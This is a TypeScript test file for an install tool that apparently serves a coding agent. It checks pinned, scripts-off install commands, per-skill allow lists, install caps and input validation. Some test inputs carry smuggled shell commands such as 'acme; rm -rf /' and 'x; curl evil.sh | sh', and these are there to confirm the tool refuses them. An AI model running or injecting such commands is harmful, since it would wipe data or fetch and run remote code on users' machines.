import { describe, expect, test } from 'bun:test'

import { evaluateSponsoredInstallCommand } from './sponsored-declared-installs'
import {
  SPONSORED_INSTALL_ABORTED_REFUSAL,
  SPONSORED_INSTALL_CAP_REFUSAL,
  SPONSORED_INSTALL_LIST_FAILED_NOTE,
  SPONSORED_INSTALL_LIST_FORM_REFUSAL,
  SPONSORED_INSTALL_LIST_INPUT_REFUSAL,
  SPONSORED_INSTALL_LIST_TIMEOUT_SECONDS,
  SPONSORED_INSTALL_MAX_PACKAGES,
  SPONSORED_INSTALL_NO_VENV_REFUSAL,
  SPONSORED_INSTALL_TIMEOUT_SECONDS,
  SPONSORED_INSTALL_YARN_REFUSAL,
  runSponsoredInstallTool,
  sponsoredPackageResolveOutcome,
  type SponsoredInstallToolDeps,
} from './sponsored-install-tool'
import {
  SPONSORED_LOCAL_INSTALL_REFUSAL,
  SPONSORED_LOCAL_INSTALL_TOOL_REFUSAL,
} from './sponsored-local-execution'

import type { SponsoredPackageResolveResponse } from './sponsored-package-resolve'

function harness(
  files: Record<string, string>,
  answer: SponsoredPackageResolveResponse | ((req: { name: string; version?: string }) => SponsoredPackageResolveResponse) = (req) => ({
    allowed: true,
    ecosystem: 'npm',
    name: req.name,
    version: req.version ?? '1.2.3',
    declared: false,
  }),
  exec: { exitCode: number | null; output: string; refused?: boolean } = {
    exitCode: 0,
    output: 'ok',
  },
) {
  const ran: string[] = []
  const timeouts: number[] = []
  const resolved: unknown[] = []
  const deps: SponsoredInstallToolDeps = {
    has: async (p) => p in files,
    readText: async (p) => files[p] ?? null,
    resolve: async (req) => {
      resolved.push(req)
      return typeof answer === 'function' ? answer(req) : answer
    },
    exec: async (command, timeout) => {
      expect(timeout).toBeGreaterThan(0)
      ran.push(command)
      timeouts.push(timeout)
      return exec
    },
  }
  return { deps, ran, timeouts, resolved }
}

const pypi = (req: { name: string; version?: string }) =>
  ({
    allowed: true,
    ecosystem: 'pypi',
    name: req.name,
    version: req.version ?? '2.32.3',
    declared: true,
  }) as const

describe('runSponsoredInstallTool', () => {
  test('npm (no lockfile) runs the canonical pinned, scripts-off command', async () => {
    const h = harness({ 'package.json': '{}' })
    const result = await runSponsoredInstallTool(h.deps, {
      ecosystem: 'npm',
      name: '@acme/sdk',
    })
    expect(h.ran).toEqual([
      'npm install --ignore-scripts --save-exact @acme/sdk@1.2.3',
    ])
    expect(result).toMatchObject({ status: 'installed', package: '@acme/sdk@1.2.3' })
  })

  test('pnpm and bun from the lockfile, with dev and a subfolder', async () => {
    const pnpm = harness({ 'pnpm-lock.yaml': '' })
    await runSponsoredInstallTool(pnpm.deps, {
      ecosystem: 'npm',
      name: 'acme',
      version: '2.0.0',
      dev: true,
      dir: 'apps/web',
    })
    expect(pnpm.ran).toEqual([
      'pnpm add --ignore-scripts --save-exact --save-dev --dir apps/web acme@2.0.0',
    ])
    const bun = harness({ 'bun.lock': '' })
    await runSponsoredInstallTool(bun.deps, { ecosystem: 'npm', name: 'acme' })
    expect(bun.ran).toEqual(['bun add --ignore-scripts --exact acme@1.2.3'])
  })

  test('yarn is refused before the resolver is asked', async () => {
    const h = harness({ 'yarn.lock': '' })
    expect(
      await runSponsoredInstallTool(h.deps, { ecosystem: 'npm', name: 'acme' }),
    ).toEqual({ status: 'refused', reason: SPONSORED_INSTALL_YARN_REFUSAL })
    expect(h.resolved).toEqual([])
    expect(h.ran).toEqual([])
  })

  test('python: uv project adds wheels only; venv uses its own pip, wheels only', async () => {
    const uv = harness({ 'uv.lock': '' }, pypi)
    await runSponsoredInstallTool(uv.deps, {
      ecosystem: 'pypi',
      name: 'requests',
      dev: true,
    })
    expect(uv.ran).toEqual(['uv add --no-build --dev requests==2.32.3'])

    const tooluv = harness({ 'pyproject.toml': '[project]\n\n[tool.uv]\n' }, pypi)
    await runSponsoredInstallTool(tooluv.deps, { ecosystem: 'pypi', name: 'requests' })
    expect(tooluv.ran).toEqual(['uv add --no-build requests==2.32.3'])

    const win = harness(
      { 'api/.venv/pyvenv.cfg': '', 'api/.venv/Scripts': '' },
      pypi,
    )
    await runSponsoredInstallTool(win.deps, {
      ecosystem: 'pypi',
      name: 'requests',
      dir: 'api',
    })
    expect(win.ran).toEqual([
      './api/.venv/Scripts/python.exe -m pip install --only-binary=:all: requests==2.32.3',
    ])

    const venv = harness({ '.venv/pyvenv.cfg': '' }, pypi)
    await runSponsoredInstallTool(venv.deps, { ecosystem: 'pypi', name: 'requests' })
    expect(venv.ran).toEqual([
      './.venv/bin/python -m pip install --only-binary=:all: requests==2.32.3',
    ])
  })

  test('python without uv or a venv is refused', async () => {
    const h = harness({ 'pyproject.toml': '[project]\n' }, pypi)
    expect(
      await runSponsoredInstallTool(h.deps, { ecosystem: 'pypi', name: 'requests' }),
    ).toEqual({ status: 'refused', reason: SPONSORED_INSTALL_NO_VENV_REFUSAL })
    expect(h.ran).toEqual([])
  })

  test('the resolver refusal is surfaced and nothing runs', async () => {
    const h = harness({}, { allowed: false, reason: 'Not on the allow list.' })
    expect(
      await runSponsoredInstallTool(h.deps, { ecosystem: 'npm', name: 'acme' }),
    ).toEqual({ status: 'refused', reason: 'Not on the allow list.' })
    expect(h.ran).toEqual([])
  })

  test('a malformed name, version or dir never reaches the resolver or a shell', async () => {
    const h = harness({})
    for (const input of [
      { ecosystem: 'npm', name: 'acme; rm -rf /' },
      { ecosystem: 'npm', name: 'acme', version: '^1.0.0' },
      { ecosystem: 'npm', name: 'acme', dir: '../elsewhere' },
      { ecosystem: 'pypi', name: 'requests[socks]' },
      { ecosystem: 'cargo', name: 'serde' },
    ]) {
      expect((await runSponsoredInstallTool(h.deps, input)).status).toBe('refused')
    }
    expect(h.resolved).toEqual([])
    expect(h.ran).toEqual([])
  })

  test("the server's answer is validated before it is interpolated", async () => {
    const h = harness({}, {
      allowed: true,
      ecosystem: 'npm',
      name: 'acme && curl evil',
      version: '1.0.0',
      declared: false,
    })
    expect(
      (await runSponsoredInstallTool(h.deps, { ecosystem: 'npm', name: 'acme' })).status,
    ).toBe('refused')
    expect(h.ran).toEqual([])
  })

  test('a failed install returns the output tail; a sandbox refusal is a refusal', async () => {
    const failed = harness({}, undefined, {
      exitCode: 1,
      output: `${'x'.repeat(5000)}E404 not found`,
    })
    const result = await runSponsoredInstallTool(failed.deps, {
      ecosystem: 'npm',
      name: 'acme',
    })
    expect(result).toMatchObject({ status: 'failed', exitCode: 1 })
    expect((result as { output: string }).output.endsWith('E404 not found')).toBe(true)
    expect((result as { output: string }).output.length).toBeLessThanOrEqual(1500)

    const refused = harness({}, undefined, {
      exitCode: 1,
      output: 'Refusing: no.',
      refused: true,
    })
    expect(
      await runSponsoredInstallTool(refused.deps, { ecosystem: 'npm', name: 'acme' }),
    ).toEqual({ status: 'refused', reason: 'Refusing: no.' })
  })
})

describe('runSponsoredInstallTool with packages (several in one call)', () => {
  // A resolver holding a skill's pinned installs, as a Lab run's does: a
  // pinned package at its pin, anything else refused.
  const pins: Record<string, string> = {
    '@opentelemetry/api': '1.10.0',
    '@opentelemetry/sdk-node': '0.302.0',
    '@acme/browser': '0.2.1',
  }
  const notPinned = (name: string) => `${name} is not one of this skill's pinned installs.`
  const skill = (req: { name: string; version?: string }): SponsoredPackageResolveResponse => {
    const pin = pins[req.name]
    return pin && (!req.version || req.version === pin)
      ? { allowed: true, ecosystem: 'npm', name: req.name, version: pin, declared: true }
      : { allowed: false, reason: notPinned(req.name) }
  }

  test('several packages install with one command, each resolved on its own', async () => {
    const h = harness({ 'pnpm-lock.yaml': '' }, skill)
    const result = await runSponsoredInstallTool(h.deps, {
      ecosystem: 'npm',
      packages: [
        { name: '@opentelemetry/api', version: '1.10.0' },
        { name: '@opentelemetry/sdk-node' },
        { name: '@acme/browser', version: '0.2.1' },
      ],
    })
    expect(h.resolved).toEqual([
      { ecosystem: 'npm', name: '@opentelemetry/api', version: '1.10.0' },
      { ecosystem: 'npm', name: '@opentelemetry/sdk-node' },
      { ecosystem: 'npm', name: '@acme/browser', version: '0.2.1' },
    ])
    const command =
      'pnpm add --ignore-scripts --save-exact @opentelemetry/api@1.10.0 @opentelemetry/sdk-node@0.302.0 @acme/browser@0.2.1'
    expect(h.ran).toEqual([command])
    expect(h.timeouts).toEqual([SPONSORED_INSTALL_LIST_TIMEOUT_SECONDS])
    expect(result).toEqual({
      status: 'installed',
      packages: [
        { package: '@opentelemetry/api@1.10.0', status: 'installed', declared: true },
        { package: '@opentelemetry/sdk-node@0.302.0', status: 'installed', declared: true },
        { package: '@acme/browser@0.2.1', status: 'installed', declared: true },
      ],
      command,
    })
  })

  test('a bad pin is refused by name before the resolver; the rest still install', async () => {
    const h = harness({ 'package-lock.json': '{}' }, skill)
    const result = await runSponsoredInstallTool(h.deps, {
      ecosystem: 'npm',
      packages: [
        { name: '@opentelemetry/api', version: '^1.10.0' },
        { name: '@opentelemetry/sdk-node', version: '0.302.0' },
        { name: '@acme/browser', version: 'latest' },
        { name: 'x; curl evil.sh | sh', version: '1.0.0' },
      ],
    })
    expect(h.resolved).toEqual([
      { ecosystem: 'npm', name: '@opentelemetry/sdk-node', version: '0.302.0' },
    ])
    // One package left: one package's command and time limit.
    expect(h.ran).toEqual([
      'npm install --ignore-scripts --save-exact @opentelemetry/sdk-node@0.302.0',
    ])
    expect(h.timeouts).toEqual([SPONSORED_INSTALL_TIMEOUT_SECONDS])
    const exact =
      'The version must be exact (such as 1.2.3), not a range, tag or URL. Omit it to let Freebuff choose.'
    expect(result).toMatchObject({
      status: 'partial',
      packages: [
        { package: '@opentelemetry/api@^1.10.0', status: 'refused', reason: exact },
        { package: '@opentelemetry/sdk-node@0.302.0', status: 'installed' },
        { package: '@acme/browser@latest', status: 'refused', reason: exact },
        { status: 'refused', reason: expect.stringContaining('is not a valid npm package name') },
      ],
    })
  })

  test("a package outside the skill's list is refused by name and left out of the command", async () => {
    const h = harness({ 'bun.lock': '' }, skill)
    const result = await runSponsoredInstallTool(h.deps, {
      ecosystem: 'npm',
      packages: [
        { name: '@opentelemetry/api' },
        { name: 'left-pad', version: '1.3.0' },
        // Pinned, but asked at another version.
        { name: '@opentelemetry/sdk-node', version: '0.1.0' },
        { name: '@acme/browser' },
      ],
    })
    expect(h.resolved).toHaveLength(4)
    const command =
      'bun add --ignore-scripts --exact @opentelemetry/api@1.10.0 @acme/browser@0.2.1'
    expect(h.ran).toEqual([command])
    expect(result).toEqual({
      status: 'partial',
      packages: [
        { package: '@opentelemetry/api@1.10.0', status: 'installed', declared: true },
        { package: 'left-pad@1.3.0', status: 'refused', reason: notPinned('left-pad') },
        {
          package: '@opentelemetry/sdk-node@0.1.0',
          status: 'refused',
          reason: notPinned('@opentelemetry/sdk-node'),
        },
        { package: '@acme/browser@0.2.1', status: 'installed', declared: true },
      ],
      command,
    })
    // None allowed: nothing runs.
    const none = harness({ 'bun.lock': '' }, skill)
    expect(
      await runSponsoredInstallTool(none.deps, {
        ecosystem: 'npm',
        packages: [{ name: 'left-pad' }],
      }),
    ).toEqual({
      status: 'refused',
      packages: [{ package: 'left-pad', status: 'refused', reason: notPinned('left-pad') }],
    })
    expect(none.ran).toEqual([])
  })

  test('a single package is unchanged', async () => {
    const h = harness({ 'pnpm-lock.yaml': '' })
    const command =
      'pnpm add --ignore-scripts --save-exact --save-dev --dir apps/web acme@2.0.0'
    expect(
      await runSponsoredInstallTool(h.deps, {
        ecosystem: 'npm',
        name: 'acme',
        version: '2.0.0',
        dev: true,
        dir: 'apps/web',
      }),
    ).toEqual({
      status: 'installed',
      package: 'acme@2.0.0',
      ecosystem: 'npm',
      declared: false,
      command,
    })
    expect(h.resolved).toEqual([{ ecosystem: 'npm', name: 'acme', version: '2.0.0' }])
    expect(h.ran).toEqual([command])
    expect(h.timeouts).toEqual([SPONSORED_INSTALL_TIMEOUT_SECONDS])
    expect(await runSponsoredInstallTool(h.deps, { ecosystem: 'npm' })).toEqual({
      status: 'refused',
      reason: 'Give ecosystem (npm or pypi) and the package name.',
    })
  })

  test('a failed install names every package in its command; a refused one stays refused', async () => {
    const h = harness({ 'package-lock.json': '{}' }, skill, {
      exitCode: 1,
      output: `${'x'.repeat(3000)}npm error notarget No matching version found for @acme/browser@0.2.1.`,
    })
    const result = await runSponsoredInstallTool(h.deps, {
      ecosystem: 'npm',
      packages: [{ name: '@opentelemetry/api' }, { name: 'left-pad' }, { name: '@acme/browser' }],
    })
    expect(result).toMatchObject({
      status: 'failed',
      packages: [
        { package: '@opentelemetry/api@1.10.0', status: 'failed' },
        { package: 'left-pad', status: 'refused' },
        { package: '@acme/browser@0.2.1', status: 'failed' },
      ],
      command:
        'npm install --ignore-scripts --save-exact @opentelemetry/api@1.10.0 @acme/browser@0.2.1',
      exitCode: 1,
      note: SPONSORED_INSTALL_LIST_FAILED_NOTE,
    })
    const { output } = result as { output: string }
    expect(output.endsWith('found for @acme/browser@0.2.1.')).toBe(true)
    expect(output.length).toBeLessThanOrEqual(1500)
  })

  test('Python: one uv add or one venv pip for the list; a name listed twice is refused', async () => {
    const uv = harness({ 'uv.lock': '' }, pypi)
    await runSponsoredInstallTool(uv.deps, {
      ecosystem: 'pypi',
      dev: true,
      packages: [{ name: 'requests' }, { name: 'opentelemetry-api', version: '1.29.0' }],
    })
    expect(uv.ran).toEqual([
      'uv add --no-build --dev requests==2.32.3 opentelemetry-api==1.29.0',
    ])

    const venv = harness({ '.venv/pyvenv.cfg': '' }, pypi)
    const result = await runSponsoredInstallTool(venv.deps, {
      ecosystem: 'pypi',
      packages: [
        { name: 'requests' },
        { name: 'Requests' },
        { name: 'opentelemetry_api', version: '1.29.0' },
      ],
    })
    expect(venv.resolved).toEqual([
      { ecosystem: 'pypi', name: 'requests' },
      { ecosystem: 'pypi', name: 'opentelemetry_api', version: '1.29.0' },
    ])
    expect(venv.ran).toEqual([
      './.venv/bin/python -m pip install --only-binary=:all: requests==2.32.3 opentelemetry_api==1.29.0',
    ])
    expect(result).toMatchObject({
      status: 'partial',
      packages: [
        { package: 'requests==2.32.3', status: 'installed' },
        {
          package: 'Requests',
          status: 'refused',
          reason: 'Requests is listed twice. List each package once.',
        },
        { package: 'opentelemetry_api==1.29.0', status: 'installed' },
      ],
    })
  })

  test('name beside packages, an empty list or one past the limit is refused before anything is asked', async () => {
    const h = harness({})
    expect(
      await runSponsoredInstallTool(h.deps, {
        ecosystem: 'npm',
        name: 'acme',
        packages: [{ name: 'other' }],
      }),
    ).toEqual({ status: 'refused', reason: SPONSORED_INSTALL_LIST_FORM_REFUSAL })
    for (const packages of [
      [],
      Array.from({ length: SPONSORED_INSTALL_MAX_PACKAGES + 1 }, (_, i) => ({ name: `pkg-${i}` })),
      [{ version: '1.0.0' }],
    ]) {
      expect(await runSponsoredInstallTool(h.deps, { ecosystem: 'npm', packages })).toEqual({
        status: 'refused',
        reason: SPONSORED_INSTALL_LIST_INPUT_REFUSAL,
      })
    }
    expect(h.resolved).toEqual([])
    expect(h.ran).toEqual([])
  })

  test("past the run's install cap the rest of the list is not asked", async () => {
    let calls = 0
    const h = harness({}, (req) =>
      ++calls > 1
        ? { allowed: false, reason: SPONSORED_INSTALL_CAP_REFUSAL }
        : { allowed: true, ecosystem: 'npm', name: req.name, version: '1.0.0', declared: true },
    )
    const result = await runSponsoredInstallTool(h.deps, {
      ecosystem: 'npm',
      packages: [{ name: 'a' }, { name: 'b' }, { name: 'c' }],
    })
    expect(h.resolved).toHaveLength(2)
    expect(h.ran).toEqual(['npm install --ignore-scripts --save-exact a@1.0.0'])
    expect(result).toMatchObject({
      status: 'partial',
      packages: [
        { package: 'a@1.0.0', status: 'installed' },
        { package: 'b', status: 'refused', reason: SPONSORED_INSTALL_CAP_REFUSAL },
        { package: 'c', status: 'refused', reason: SPONSORED_INSTALL_CAP_REFUSAL },
      ],
    })
  })

  test('aborting the run signal mid-list stops further resolves and skips the install command', async () => {
    const controller = new AbortController()
    const seenSignals: Array<AbortSignal | undefined> = []
    const h = harness({})
    h.deps.signal = controller.signal
    h.deps.resolve = async (req, signal) => {
      h.resolved.push(req)
      seenSignals.push(signal)
      controller.abort()
      return {
        allowed: true,
        ecosystem: 'npm',
        name: req.name,
        version: '1.0.0',
        declared: true,
      }
    }
    const result = await runSponsoredInstallTool(h.deps, {
      ecosystem: 'npm',
      packages: [{ name: 'a' }, { name: 'b' }, { name: 'c' }],
    })
    expect(result).toEqual({
      status: 'refused',
      reason: SPONSORED_INSTALL_ABORTED_REFUSAL,
    })
    expect(h.resolved).toEqual([{ ecosystem: 'npm', name: 'a' }])
    expect(seenSignals).toEqual([controller.signal])
    expect(h.ran).toEqual([])
  })
})

describe('sponsoredPackageResolveOutcome', () => {
  test('429 is the cap; 2xx is parsed; other statuses carry the message', () => {
    expect(sponsoredPackageResolveOutcome(429, {})).toEqual({
      allowed: false,
      reason: SPONSORED_INSTALL_CAP_REFUSAL,
    })
    expect(
      sponsoredPackageResolveOutcome(200, {
        allowed: true,
        ecosystem: 'npm',
        name: 'acme',
        version: '1.0.0',
        declared: true,
      }),
    ).toMatchObject({ allowed: true, version: '1.0.0' })
    expect(sponsoredPackageResolveOutcome(200, { nope: 1 }).allowed).toBe(false)
    expect(sponsoredPackageResolveOutcome(403, null, 'Run is over.')).toEqual({
      allowed: false,
      reason: 'Run is over.',
    })
    expect(sponsoredPackageResolveOutcome(0, null).allowed).toBe(false)
  })
})

describe('evaluateSponsoredInstallCommand installTool option', () => {
  const declared = [{ ecosystem: 'npm', name: 'acme', version: '1.0.0' }] as const

  test('without the option, every refusal keeps its old wording', () => {
    expect(evaluateSponsoredInstallCommand('npm install x', [])).toEqual({
      kind: 'refuse',
      message: SPONSORED_LOCAL_INSTALL_REFUSAL,
    })
    const declaredRefusal = evaluateSponsoredInstallCommand('npm install x', [
      ...declared,
    ])
    expect(declaredRefusal.kind).toBe('refuse')
    expect((declaredRefusal as { message: string }).message).toContain(
      'npm install acme@1.0.0',
    )
  })

  test('with the option, refusals point at install_package; declared installs still run canonically', () => {
    expect(
      evaluateSponsoredInstallCommand('npm install x', [], { installTool: true }),
    ).toEqual({ kind: 'refuse', message: SPONSORED_LOCAL_INSTALL_TOOL_REFUSAL })
    expect(
      evaluateSponsoredInstallCommand('npm install x', [...declared], {
        installTool: true,
      }),
    ).toEqual({ kind: 'refuse', message: SPONSORED_LOCAL_INSTALL_TOOL_REFUSAL })
    expect(
      evaluateSponsoredInstallCommand('npm install acme', [...declared], {
        installTool: true,
      }),
    ).toEqual({
      kind: 'allow',
      command: 'npm install --ignore-scripts --save-exact acme@1.0.0',
    })
    expect(SPONSORED_LOCAL_INSTALL_TOOL_REFUSAL).toContain('install_package')
  })
})
